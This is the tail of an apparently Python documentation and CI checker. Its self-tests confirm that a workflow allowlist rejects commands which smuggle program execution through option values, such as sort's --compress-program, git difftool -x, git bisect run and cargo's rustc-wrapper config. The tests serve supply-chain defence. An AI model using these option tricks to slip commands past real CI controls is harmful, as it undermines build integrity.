            ("sort_compress_program", "sort --compress-program=frobnicate file", "sort --compress-program"),
            ("git_grep_pager", "git grep --open-files-in-pager=frobnicate pattern", "pager/external-diff"),
        ):
            expect_fail(
                f"neg_wf_r15b_{r15b_case}",
                wf_append(f"      - run: {r15b_cmd}\n", fname="ci.yml"),
                r15b_expect,
            )

        # 29. Round-16 residual: value-option values must not pose as the
        # pinned package (`npx --cache playwright some-pkg`), extra rustup
        # channels, git subcommands outside the read-only allowlist
        # (`difftool`/`bisect run`/`fetch-pack`), `cargo install` config /
        # registry options, `docker builder build`, and every `pull` image.
        for r16_case, r16_cmd, r16_expect in (
            ("npx_cache_value_pkg", "npx --cache playwright some-pkg", "npx may only run"),
            ("npx_prefix_value_pkg", "npx --prefix playwright some-pkg", "npx may only run"),
            ("rustup_update_extra", "rustup update 1.100.1 stable", "rustup update"),
            ("rustup_default_extra", "rustup default 1.100.1 nightly", "rustup default"),
            ("git_difftool", "git difftool -y -x frobnicate HEAD", "git difftool"),
            ("git_bisect_run", "git bisect run frobnicate", "git bisect"),
            ("git_mergetool", "git mergetool -y", "git mergetool"),
            ("git_fetch_pack", "git fetch-pack --all https://example.com/x.git", "git fetch-pack"),
            (
                "cargo_install_config",
                "cargo install --git https://example.com/x --rev " + "a" * 40
                + " some-tool --locked --config build.rustc-wrapper=frobnicate",
                "cargo install",
            ),
            (
                "cargo_install_index",
                "cargo install --index https://example.com/index --git "
                "https://example.com/x --rev " + "a" * 40 + " some-tool --locked",
                "cargo install",
            ),
            ("docker_builder_build", "docker builder build .", "docker build"),
            (
                "docker_pull_multi",
                "docker pull alpine@sha256:" + "a" * 64 + " ubuntu:latest",
                "must be pinned by @sha256",
            ),
        ):
            expect_fail(
                f"neg_wf_r16_{r16_case}",
                wf_append(f"      - run: {r16_cmd}\n", fname="ci.yml"),
                r16_expect,
            )

        def add_symbol_pair(d: pathlib.Path) -> None:
            lua_p = d / "docs/guide/tools/codeblock.lua"
            lua_p.write_text(
                lua_p.read_text(encoding="utf-8").replace(
                    "  [0x00F7] = true, -- ÷",
                    "  [0x00F7] = true, -- ÷\n  [0x2603] = true, -- ☃",
                    1,
                ),
                encoding="utf-8",
            )
            tex_p = d / "docs/guide/tools/header.tex"
            tex_p.write_text(
                tex_p.read_text(encoding="utf-8").replace(
                    '  \\XeTeXcharclass"00F7=\\guidesymclass',
                    '  \\XeTeXcharclass"00F7=\\guidesymclass\n  \\XeTeXcharclass"2603=\\guidesymclass',
                    1,
                ),
                encoding="utf-8",
            )

        pos_symbol_dir = base / "pos_symbol_addition"
        shutil.copytree(pos_dir, pos_symbol_dir)
        add_symbol_pair(pos_symbol_dir)
        sym_errs, _, _ = check_guide_tree(
            pos_symbol_dir, write=False, min_chapter_pairs=2, min_glossary_sections=2, min_glossary_terms=2
        )
        if sym_errs:
            failures.append(
                f"self-test positive control `pos_symbol_table_addition` unexpectedly failed: {sym_errs}"
            )

        def positive_control(case_name: str, mutate_fn: Any) -> None:
            case_dir = base / case_name
            shutil.copytree(pos_dir, case_dir)
            mutate_fn(case_dir)
            p_errs, _, _ = check_guide_tree(
                case_dir, write=False, min_chapter_pairs=2, min_glossary_sections=2, min_glossary_terms=2
            )
            if p_errs:
                failures.append(
                    f"self-test positive control `{case_name}` unexpectedly failed: {p_errs}"
                )

        positive_control(
            "pos_apt_target_release_option",
            wf_append("      - run: sudo apt-get install -t noble pandoc=3.1.3+ds-2\n", fname="ci.yml"),
        )
        positive_control(
            "pos_apt_dashdash_pinned",
            wf_append("      - run: sudo apt-get install -y -- pandoc=3.1.3+ds-2\n", fname="ci.yml"),
        )
        positive_control(
            "pos_check_guide_python_invocation",
            wf_append("      - run: python3 scripts/check_guide.py\n", fname="ci.yml"),
        )
        positive_control(
            "pos_composite_docker_digest",
            lambda d: add_composite_action(
                d,
                "name: probe\nruns:\n  using: docker\n  image: docker://alpine@sha256:" + "a" * 64 + "\n",
            ),
        )
        positive_control(
            "pos_composite_multiline_flow_digest",
            lambda d: add_composite_action(
                d,
                "name: probe\nruns: {\n  using: docker, image: docker://alpine@sha256:"
                + "a" * 64 + "\n}\n",
            ),
        )
        positive_control(
            "pos_runs_on_multiline_flow_exact",
            wf_append(
                "  good-job: {\n"
                "    runs-on: ubuntu-24.04,\n"
                "    steps: [{run: echo hi}]\n"
                "  }\n",
                fname="ci.yml",
            ),
        )
        positive_control(
            "pos_container_nested_mapping_pinned_digest",
            wf_append(
                "  good-container-job:\n"
                "    runs-on: ubuntu-24.04\n"
                "    container:\n"
                "      image: alpine@sha256:" + "a" * 64 + "\n"
                "      options: --cpus 1\n"
                "    steps:\n"
                "      - run: echo hi\n",
                fname="ci.yml",
            ),
        )
        positive_control(
            "pos_container_multiline_scalar_pinned_digest",
            wf_append(
                "  good-scalar-container:\n"
                "    runs-on: ubuntu-24.04\n"
                "    container:\n"
                "      alpine@sha256:" + "b" * 64 + "\n"
                "    steps:\n"
                "      - run: echo hi\n",
                fname="ci.yml",
            ),
        )
        positive_control(
            "pos_runs_on_multiline_scalar_pinned",
            wf_append(
                "  good-scalar-runner:\n"
                "    runs-on:\n"
                "      ubuntu-24.04\n"
                "    steps:\n"
                "      - run: echo hi\n",
                fname="ci.yml",
            ),
        )
        positive_control(
            "pos_composite_action_bash_step_pinned_python",
            lambda d: add_composite_action(
                d,
                "name: good-composite\nruns:\n  using: composite\n  steps:\n"
                "    - shell: bash\n"
                "      run: python3 scripts/check_guide.py\n",
            ),
        )
        positive_control(
            "pos_shell_arg_sh_file_mention_and_setup_node",
            wf_append(
                "      - uses: actions/setup-node@49933ea5288caeca8642d1e84afbd3f7d6820020\n"
                "        with:\n"
                "          node-version: 22.11.0\n"
                "      - run: test -s scripts/check.sh\n",
                fname="ci.yml",
            ),
        )
        positive_control(
            "pos_r12_check_guide_check_pdf_flag",
            wf_append("      - run: python3 scripts/check_guide.py --check-pdf\n", fname="ci.yml"),
        )
        positive_control(
            "pos_r12_aptitude_and_nala_pinned",
            wf_append(
                "      - run: |\n"
                "          sudo aptitude install -y pandoc=3.1.3+ds-2\n"
                "          sudo nala install -y pandoc=3.1.3+ds-2\n",
                fname="ci.yml",
            ),
        )
        positive_control(
            "pos_r12_docker_run_pinned_digest_and_flow_container",
            wf_append(
                "  good-docker-job:\n"
                "    runs-on: ubuntu-24.04\n"
                "    container: {image: alpine@sha256:" + "c" * 64 + ", options: --cpus 1}\n"
                "    steps:\n"
                "      - run: docker run --rm alpine@sha256:" + "d" * 64 + " echo ok\n",
                fname="ci.yml",
            ),
        )
        positive_control(
            "pos_r12_echo_write_and_allowlisted_tool_write",
            wf_append(
                "      - run: |\n"
                "          echo --write\n"
                "          sha256sum --write docs/guide/README.md\n",
                fname="ci.yml",
            ),
        )
        positive_control(
            "pos_r12_single_quoted_backticks_and_step_names",
            wf_append(
                "      - name: use-node\n"
                "        run: echo '`hi`'\n"
                '      - name: "R interpreter mention"\n'
                '        run: "echo \'`hi`\'"\n'
                "      - {name: use-node, run: echo ok}\n",
                fname="ci.yml",
            ),
        )
        positive_control(
            "pos_r12_double_backslash_literal_no_over_unescape",
            wf_append(
                "      - run: |\n"
                "          echo pn\\\\pm dlx some-pkg\n"
                "          echo 'pn\\pm dlx'\n",
                fname="ci.yml",
            ),
        )
        positive_control(
            "pos_r13_corepack_prepare_exact_version_and_lockfile_installs",
            wf_append(
                "      - run: |\n"
                "          corepack enable\n"
                "          corepack prepare yarn@4.5.0 --activate\n"
                "          pnpm install --frozen-lockfile\n"
                "          yarn install --immutable\n"
                "          pnpm run build\n"
                "          yarn run build\n",
                fname="ci.yml",
            ),
        )
        positive_control(
            "pos_r13_interpreter_names_in_step_names_only",
            wf_append(
                '      - name: "ghci ocaml bb janet hy gosh matlab R4.3 mention"\n'
                "        run: echo ok\n",
                fname="ci.yml",
            ),
        )
        positive_control(
            "pos_r14_corepack_yarn_pnpm_exact_versions",
            wf_append(
                "      - run: |\n"
                "          corepack install --global yarn@4.5.0\n"
                "          corepack pack yarn@4.5.0\n"
                "          yarn set version 4.5.0\n"
                "          pnpm env use --global 22.11.0\n",
                fname="ci.yml",
            ),
        )
        positive_control(
            "pos_r14_allowlisted_lead_commands",
            wf_append(
                "      - run: |\n"
                "          printf ok\n"
                "          mkdir -p out\n"
                "          cp -a docs/guide/README.md out/\n"
                "          sha256sum out/README.md\n"
                "          test -s out/README.md\n",
                fname="ci.yml",
            ),
        )
        positive_control(
            "pos_r15_lockfile_installs_and_exact_forms",
            wf_append(
                "      - run: |\n"
                "          npm ci --no-audit --no-fund\n"
                "          pnpm i --frozen-lockfile\n"
                "          yarn install --frozen-lockfile\n"
                "          pnpm env --global use 22.11.0\n"
                "          docker image pull alpine@sha256:" + "e" * 64 + "\n"
                "          rustup default 1.100.1\n"
                "          rustup toolchain list\n",
                fname="ci.yml",
            ),
        )
        positive_control(
            "pos_r15_quoted_delimiters_are_literal",
            wf_append(
                "      - run: |\n"
                "          echo \"a; b\"\n"
                "          echo \"a | b\"\n"
                "          grep -F \"a;b\" docs/guide/README.md\n",
                fname="ci.yml",
            ),
        )
        positive_control(
            "pos_r15b_path_qualified_pinned_tools",
            wf_append(
                "      - run: |\n"
                "          /usr/bin/npm ci\n"
                "          /usr/bin/docker run --rm alpine@sha256:" + "f" * 64 + " echo ok\n"
                "          sort docs/guide/README.md\n"
                "          git grep pattern\n",
                fname="ci.yml",
            ),
        )
        positive_control(
            "pos_r16_readonly_git_and_pinned_forms",
            wf_append(
                "      - run: |\n"
                "          git status --porcelain\n"
                "          git log --oneline -1\n"
                "          git diff --stat\n"
                "          npx playwright --version\n"
                "          rustup update 1.100.1\n"
                "          docker pull alpine@sha256:" + "a" * 64 + "\n",
                fname="ci.yml",
            ),
        )
        positive_control(
            "pos_r14_heredoc_body_is_data",
            wf_append(
                "      - run: |\n"
                "          cat <<EOF\n"
                "          frobnicate is only heredoc data here\n"
                "          EOF\n"
                "          echo done\n",
                fname="ci.yml",
            ),
        )

        # Verify `--check-pdf` manifest and PDF output validator (negative + positive).
        pdf_probe_dir = base / "pdf_manifest_probe"
        shutil.copytree(pos_dir, pdf_probe_dir)
        if not check_pdf_manifest(pdf_probe_dir):
            failures.append("self-test `--check-pdf` did not fail when docs/guide/pdf/manifest.json is absent")
        pdf_out_dir = pdf_probe_dir / "docs" / "guide" / "pdf"
        pdf_out_dir.mkdir(parents=True, exist_ok=True)
        for lang in LANGS:
            (pdf_out_dir / f"klaw-guide-{lang}.pdf").write_bytes(
                f"%PDF-1.7\n% {lang} guide\n1 0 obj\n<<>>\nendobj\n%%EOF\n".encode("utf-8")
            )
        valid_manifest = {
            lang: {
                "pdf": f"klaw-guide-{lang}.pdf",
                "source_sha256": guide_source_hash(pdf_probe_dir, lang),
            }
            for lang in LANGS
        }
        (pdf_out_dir / "manifest.json").write_text(
            json.dumps(valid_manifest, indent=2) + "\n", encoding="utf-8"
        )
        pdf_ok_errs = check_pdf_manifest(pdf_probe_dir)
        if pdf_ok_errs:
            failures.append(f"self-test `--check-pdf` valid manifest unexpectedly failed: {pdf_ok_errs}")
        stale_manifest = dict(valid_manifest)
        stale_manifest["ko"] = {"pdf": "klaw-guide-ko.pdf", "source_sha256": "0" * 64}
        (pdf_out_dir / "manifest.json").write_text(
            json.dumps(stale_manifest, indent=2) + "\n", encoding="utf-8"
        )
        if not any("stale" in e or "오래됨" in e for e in check_pdf_manifest(pdf_probe_dir)):
            failures.append("self-test `--check-pdf` did not reject stale source_sha256")

        def read_only_tree_cleanup(d: pathlib.Path) -> None:
            ro = d / "readonly_probe"
            (ro / "sub").mkdir(parents=True)
            f = ro / "sub" / "obj"
            f.write_text("x", encoding="utf-8")
            os.chmod(f, stat.S_IREAD)
            os.chmod(ro / "sub", stat.S_IREAD | stat.S_IXUSR)
            remove_tree(ro)
            if ro.exists():
                failures.append("self-test read-only tree cleanup failed to remove the directory")

        read_only_tree_cleanup(base)

        for skip_flag in ("--skip", "--skip-self-test"):
            cli_res = subprocess.run(
                [sys.executable, str(real_root / "scripts" / "check_guide.py"), skip_flag],
                text=True,
                capture_output=True,
                check=False,
            )
            if cli_res.returncode == 0 or "unrecognized arguments" not in cli_res.stderr:
                failures.append(
                    f"self-test CLI gate bypass `{skip_flag}` was not rejected as an unknown argument"
                )

    return failures


TEXT_HASH_EXTS = {
    "md", "markdown", "txt", "tex", "sty", "cls", "lua", "bib", "json", "yaml", "yml", "toml",
}


def _guide_files_sorted(dir_path: pathlib.Path, what: str) -> list[tuple[str, pathlib.Path]]:
    if not os.path.lexists(dir_path):
        raise ValueError(f"{what} directory does not exist")
    st_root = os.lstat(dir_path)
    if stat.S_ISLNK(st_root.st_mode) or not stat.S_ISDIR(st_root.st_mode):
        raise ValueError(f"{what} must be a real directory (not a symlink)")
    out: list[tuple[str, pathlib.Path]] = []

    def walk(cur: pathlib.Path, prefix: str) -> None:
        for ent in os.scandir(cur):
            rel = f"{prefix}/{ent.name}" if prefix else ent.name
            st = os.lstat(ent.path)
            if stat.S_ISLNK(st.st_mode):
                raise ValueError(f"{what}{rel}: symlink is forbidden in PDF source input")
            if stat.S_ISDIR(st.st_mode):
                walk(pathlib.Path(ent.path), rel)
            elif stat.S_ISREG(st.st_mode):
                out.append((rel, pathlib.Path(ent.path)))
            else:
                raise ValueError(f"{what}{rel}: non-regular file is forbidden in PDF source input")

    walk(dir_path, "")
    out.sort(key=lambda item: item[0])
    return out


def guide_source_hash(root: pathlib.Path, lang: str) -> str:
    """Compute the exact `klaw-tools guide-check` SHA-256 over guide sources for `lang`."""
    guide = root / "docs" / "guide"
    entries: list[tuple[str, pathlib.Path]] = []
    for rel, p in _guide_files_sorted(guide / lang, f"docs/guide/{lang}/"):
        entries.append((f"docs/guide/{lang}/{rel}", p))
    cl_path = guide / "CHANGELOG.md"
    if not os.path.lexists(cl_path):
        raise ValueError("docs/guide/CHANGELOG.md does not exist")
    cl_st = os.lstat(cl_path)
    if stat.S_ISLNK(cl_st.st_mode) or not stat.S_ISREG(cl_st.st_mode):
        raise ValueError("docs/guide/CHANGELOG.md must be a regular non-symlink file")
    entries.append(("docs/guide/CHANGELOG.md", cl_path))
    for rel, p in _guide_files_sorted(guide / "tools", "docs/guide/tools/"):
        entries.append((f"docs/guide/tools/{rel}", p))

    h = hashlib.sha256()
    for name, path in entries:
        raw = path.read_bytes()
        ext = pathlib.PurePosixPath(name).suffix.lstrip(".").lower()
        content = raw.replace(b"\r\n", b"\n") if ext in TEXT_HASH_EXTS else raw
        nb = name.encode("utf-8")
        h.update(b"N" + len(nb).to_bytes(8, "big") + nb + b"C" + len(content).to_bytes(8, "big") + content)
    return h.hexdigest()


def check_pdf_manifest(root: pathlib.Path) -> list[str]:
    """Verify `docs/guide/pdf/manifest.json` source hashes and PDF outputs (`--check-pdf`)."""
    issues: list[str] = []
    pdf_dir = root / "docs" / "guide" / "pdf"
    man_path = pdf_dir / "manifest.json"
    if not os.path.lexists(man_path):
        return ["docs/guide/pdf/manifest.json does not exist (run `klaw-tools guide-build`)"]
    man_st = os.lstat(man_path)
    if stat.S_ISLNK(man_st.st_mode) or not stat.S_ISREG(man_st.st_mode):
        return ["docs/guide/pdf/manifest.json must be a regular non-symlink file"]
    try:
        raw = man_path.read_text(encoding="utf-8")
    except OSError as exc:
        return [f"docs/guide/pdf/manifest.json read failed: {exc}"]

    dup_keys: list[str] = []

    def _no_dup_pairs(pairs: list[tuple[str, Any]]) -> dict[str, Any]:
        d: dict[str, Any] = {}
        for k, v in pairs:
            if k in d:
                dup_keys.append(k)
            d[k] = v
        return d

    try:
        man = json.loads(raw, object_pairs_hook=_no_dup_pairs)
    except json.JSONDecodeError as exc:
        return [f"docs/guide/pdf/manifest.json invalid JSON: {exc}"]
    if not isinstance(man, dict):
        return ["docs/guide/pdf/manifest.json top-level value must be a JSON object"]
    if dup_keys:
        return [f"docs/guide/pdf/manifest.json contains duplicate key `{dup_keys[0]}`"]

    seen_names: dict[str, str] = {}
    seen_realpaths: dict[str, str] = {}
    for lang in LANGS:
        ent = man.get(lang)
        if not isinstance(ent, dict):
            issues.append(f"docs/guide/pdf/manifest.json missing object entry for `{lang}`")
            continue
        try:
            expected_sha = guide_source_hash(root, lang)
        except ValueError as exc:
            issues.append(f"pdf/klaw-guide-{lang}.pdf source hash failed: {exc}")
            continue
        if ent.get("source_sha256") != expected_sha:
            issues.append(
                f"pdf/klaw-guide-{lang}.pdf is stale relative to current guide sources "
                f"(manifest={ent.get('source_sha256')}, actual={expected_sha})"
            )
        pdf_name = ent.get("pdf", f"klaw-guide-{lang}.pdf")
        if (
            not isinstance(pdf_name, str)
            or not pdf_name
            or pdf_name.startswith(".")
            or "/" in pdf_name
            or "\\" in pdf_name
            or ".." in pdf_name
            or not pdf_name.endswith(".pdf")
        ):
            issues.append(f"docs/guide/pdf/manifest.json invalid pdf filename for `{lang}`: `{pdf_name}`")
            continue
        if pdf_name in seen_names:
            issues.append(
                f"docs/guide/pdf/manifest.json duplicate pdf filename `{pdf_name}` ({seen_names[pdf_name]}, {lang})"
            )
            continue
        seen_names[pdf_name] = lang
        pdf_path = pdf_dir / pdf_name
        if not os.path.lexists(pdf_path):
            issues.append(f"pdf/{pdf_name} does not exist")
            continue
        pst = os.lstat(pdf_path)
        if stat.S_ISLNK(pst.st_mode) or not stat.S_ISREG(pst.st_mode):
            issues.append(f"pdf/{pdf_name} must be a regular non-symlink file")
            continue
        rp = os.path.realpath(pdf_path)
        if rp in seen_realpaths and seen_realpaths[rp] != lang:
            issues.append(f"pdf/{pdf_name} points to the same file as `{seen_realpaths[rp]}`")
            continue
        seen_realpaths[rp] = lang
        data = pdf_path.read_bytes()
        if not data.startswith(b"%PDF-") or b"%%EOF" not in data:
            issues.append(f"pdf/{pdf_name} is not a complete PDF (`%PDF-` header or `%%EOF` trailer missing)")
    return issues


def main() -> int:
    ap = argparse.ArgumentParser(
        description="Check or update docs/guide mechanical invariants.", allow_abbrev=False
    )
    ap.add_argument("--root", default=None, help="Repository root (defaults to parent of scripts/)")
    ap.add_argument("--write", action="store_true", help="Regenerate index.json and README.md marker tables")
    ap.add_argument("--test-pdf", action="store_true", help="Run pandoc + XeLaTeX positive/negative regression tests")
    ap.add_argument("--check-pdf", action="store_true", help="Verify docs/guide/pdf/manifest.json source hashes and PDF outputs")
    args = ap.parse_args()

    root = pathlib.Path(args.root).resolve() if args.root else pathlib.Path(__file__).resolve().parent.parent

    # Self-tests are always part of the gate (no --skip flag, no abbreviation).
    # Under --write they run BEFORE any file is rewritten, so --write cannot
    # auto-fix or hide a broken Lua/TeX/workflow tree (INV-03/INV-10).
    self_test_errors: list[str] = []
    errors: list[str] = []
    if args.write:
        self_test_errors = run_markdown_self_tests(root)
        if self_test_errors:
            errors.extend(self_test_errors)
            tree_errors, chapters_by_lang, glossary_tables = check_guide_tree(root, write=False)
            errors.extend(tree_errors)
        else:
            errors, chapters_by_lang, glossary_tables = check_guide_tree(root, write=True)
    else:
        errors, chapters_by_lang, glossary_tables = check_guide_tree(root, write=False)
        self_test_errors = run_markdown_self_tests(root)
        errors.extend(self_test_errors)

    # Supply-chain contract gate (#17: dependabot.yml, Node engine contract, action SHA
    # pinning). Runs here too because CI's `check` job invokes check_guide.py directly;
    # fail closed if the sibling module cannot be imported or run.
    try:
        scripts_dir = str(pathlib.Path(__file__).resolve().parent)
        if scripts_dir not in sys.path:
            sys.path.insert(0, scripts_dir)
        import check_supply_chain  # type: ignore[import-not-found]
        errors.extend(check_supply_chain.run_all(root))
    except Exception as exc:  # noqa: BLE001 - fail closed on any loader/checker error
        errors.append(f"supply-chain check failed to run: {exc}")

    if args.test_pdf:
        errors.extend(run_pdf_regression_tests(root))
    if args.check_pdf:
        errors.extend(check_pdf_manifest(root))

    if errors:
        for e in errors:
            print(f"FAIL: {e}", file=sys.stderr)
        print(f"guide check failed: {len(errors)} issue(s)", file=sys.stderr)
        return 1

    print(
        f"guide check ok ({len(chapters_by_lang['ko'])} ko/en chapter pairs, "
        f"{sum(glossary_tables.get('ko', []))} glossary terms, self-tests ok"
        f"{', pdf tests ok' if args.test_pdf else ''}"
        f"{', pdf manifest ok' if args.check_pdf else ''})"
    )
    return 0


if __name__ == "__main__":
    sys.exit(main())
